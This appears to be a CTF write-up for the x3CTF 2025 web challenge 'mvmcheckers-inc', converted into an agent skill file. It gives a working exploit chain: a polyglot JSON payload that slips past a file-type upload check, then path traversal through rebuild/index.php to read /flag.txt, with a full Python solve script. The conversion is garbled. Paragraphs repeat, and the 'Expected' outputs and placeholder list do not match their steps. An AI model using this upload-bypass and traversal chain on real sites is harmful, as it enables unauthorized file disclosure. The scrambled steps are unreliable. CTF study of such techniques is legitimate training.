---
id: challenge-mvmcheckers-inc-edee23
name: mvmcheckers-inc
description: Contributor: @siunam, @ensy.zip, @ozetta, @.twy 24 solves / 211 points Author: @joneswastaken Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆
category: web
triggers: [mvmcheckers-inc, file_upload, x 3 ctf 2025]
tools: [python, file, foremost, docker]
artifacts: [.zip, .json, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-24d1cc72d576
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# mvmcheckers-inc

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-24d1cc72d576.json` (`TECH-89BF5445E9152031`)
**Source validation:** `imported`

## When to use

- mvmcheckers-inc
- file_upload
- X 3 CTF 2025

## Steps

### 1. Enumeration

Index page: In here, we can view different pages, including: "Magicians", "Magician Administration", "Booking", and "About". Let's quickly walk through them. In page "Magicians", we can read different magicians' details: Nothing interesting. Page "Magician Administration": In here, we can add a magician with our specified name and image. Page "Booking": Nothing weird except the request path: /rebuild/?page=booking.json. Hmm... The page parameter looks interesting, maybe the backend is including

```bash
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|17:28:48(HKT)]
└> echo -n 'foooidsc' > image_file
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|17:29:19(HKT)]
└> file -b image_file
Apple QuickTime image (fast start)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|16:06:58(HKT)] └> file MVMCheckers-Inc.tar.gz MVMCheckers-Inc.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 614400 ┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|16:07:00(HKT)] └> tar xvf MVMCheckers-Inc.tar.gz MVMCheckers-Inc/ MVMCheckers-Inc/docker-compose.yml MVMCheckers-Inc/src/ MVMCheckers-Inc/src/booking.php MVMCheckers-Inc/src/rebuild/ MVMCheckers-Inc/src/rebuild/index.php [...]

### 2. Enumeration (command 2)

Index page: In here, we can view different pages, including: "Magicians", "Magician Administration", "Booking", and "About". Let's quickly walk through them. In page "Magicians", we can read different magicians' details: Nothing interesting. Page "Magician Administration": In here, we can add a magician with our specified name and image. Page "Booking": Nothing weird except the request path: /rebuild/?page=booking.json. Hmm... The page parameter looks interesting, maybe the backend is including

```bash
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|17:30:10(HKT)]
└> echo -n '{"AAidsc":"bar", "sections": [{"type": "link", "tag": "i", "value": "/flag.txt"}]}' > image_file
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|17:30:14(HKT)]
└> file -b image_file
JSON text data
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|16:06:58(HKT)] └> file MVMCheckers-Inc.tar.gz MVMCheckers-Inc.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 614400 ┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|16:07:00(HKT)] └> tar xvf MVMCheckers-Inc.tar.gz MVMCheckers-Inc/ MVMCheckers-Inc/docker-compose.yml MVMCheckers-Inc/src/ MVMCheckers-Inc/src/booking.php MVMCheckers-Inc/src/rebuild/ MVMCheckers-Inc/src/rebuild/index.php [...]

### 3. Exploitation

To do so, we need to make the JSON file's syntax invalid using a \ character like this: Nice! We can now make it as a valid JSON file on the rebuild/index.php side, and as an image file on the file command side. Armed with above information, we can get the flag via: 1. Upload the above polyglot JSON file 2. Using path traversal vulnerability at rebuild/index.php to read the included flag file via the page GET parameter To automate the above steps, I've written the following Python solve script: Documented artifact: \{"Aidsc":"bar", "sections": [{"type": "link", "tag": "i", "value": "/flag.txt"}]}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|20:01:53(HKT)] └> python3 solve.py [*] Uploading polyglot JSON file... [*] Retrieving the flag... [+] Flag: <REDACTED_FLAG>

### 4. Exploitation (command 2)

To do so, we need to make the JSON file's syntax invalid using a \ character like this: Nice! We can now make it as a valid JSON file on the rebuild/index.php side, and as an image file on the file command side. Armed with above information, we can get the flag via: 1. Upload the above polyglot JSON file 2. Using path traversal vulnerability at rebuild/index.php to read the included flag file via the page GET parameter To automate the above steps, I've written the following Python solve script:

```bash
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|19:47:26(HKT)]
└> echo -n '\{"Aidsc":"bar", "sections": [{"type": "link", "tag": "i", "value": "/flag.txt"}]}' > image_file
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|19:47:31(HKT)]
└> file -b image_file
Apple QuickTime image (fast start)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|20:01:53(HKT)] └> python3 solve.py [*] Uploading polyglot JSON file... [*] Retrieving the flag... [+] Flag: <REDACTED_FLAG>

### 5. Exploitation (command 3)

To do so, we need to make the JSON file's syntax invalid using a \ character like this: Nice! We can now make it as a valid JSON file on the rebuild/index.php side, and as an image file on the file command side. Armed with above information, we can get the flag via: 1. Upload the above polyglot JSON file 2. Using path traversal vulnerability at rebuild/index.php to read the included flag file via the page GET parameter To automate the above steps, I've written the following Python solve script:

```python
#!/usr/bin/env python3
import requests
import random
import string
import re

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.RANDOM_FILENAME = ''.join(random.choices(string.ascii_letters, k=10))
        self.QUICKTIME_IMAGE_MAGIC_NUMBER = 'idsc' # https://github.com/waviq/PHP/blob/master/Laravel-Orang1/public/filemanager/connectors/php/plugins/rsc/share/magic.mime#L672
        self.PAYLOAD = f'\\{{"A{self.QUICKTIME_IMAGE_MAGIC_NUMBER}":"bar","sections":[{{"type": "link", "tag": "i", "value": "/flag.txt"}}]}}'
        self.FLAG_REGEX = re.compile(r'(MVM{.*})')

    def upload(self):
        print('[*] Uploading polyglot JSON file...')
        
        data = { 'name': self.RANDOM_FILENAME }
        files = { 'magician': (self.RANDOM_FILENAME, self.PAYLOAD) }
        responseText = requests.post(f'{self.baseUrl}/administration.php', data=data, files=files).text
        if 'Magician successfully uploaded!' not in responseText:
            print('[-] Upload failed!')
            exit(0)

    def getFlag(self):
        print('[*] Retrieving the flag...')

        parameter = { 'page': f'../magicians/{self.RANDOM_FILENAME}.magic' }
        responseText = requests.get(f'{self.baseUrl}/rebuild/index.php', params=parameter).text
        flag = self.FLAG_REGEX.search(responseText).group(0)
        if flag is None:
            print('[-] Flag not found!')

        print(f'[+] Flag: {flag}')

    def solve(self):
        self.upload()
        self.getFlag()

if __name__ == '__main__':
    # baseUrl = 'http://localhost' # for local testing
    baseUrl = 'https://98ee1aac-3b5f-49c0-a2eb-883ae3eb4eb1.x3c.tf:31337'
    solver = Solver(baseUrl)

    solver.solve()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|20:01:53(HKT)] └> python3 solve.py [*] Uploading polyglot JSON file... [*] Retrieving the flag... [+] Flag: <REDACTED_FLAG>

## Placeholders to review

`HKT`, `RANDOM_FILENAME`, `QUICKTIME_IMAGE_MAGIC_NUMBER`, `PHP`, `L672`, `PAYLOAD`, `FLAG_REGEX`, `MVM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
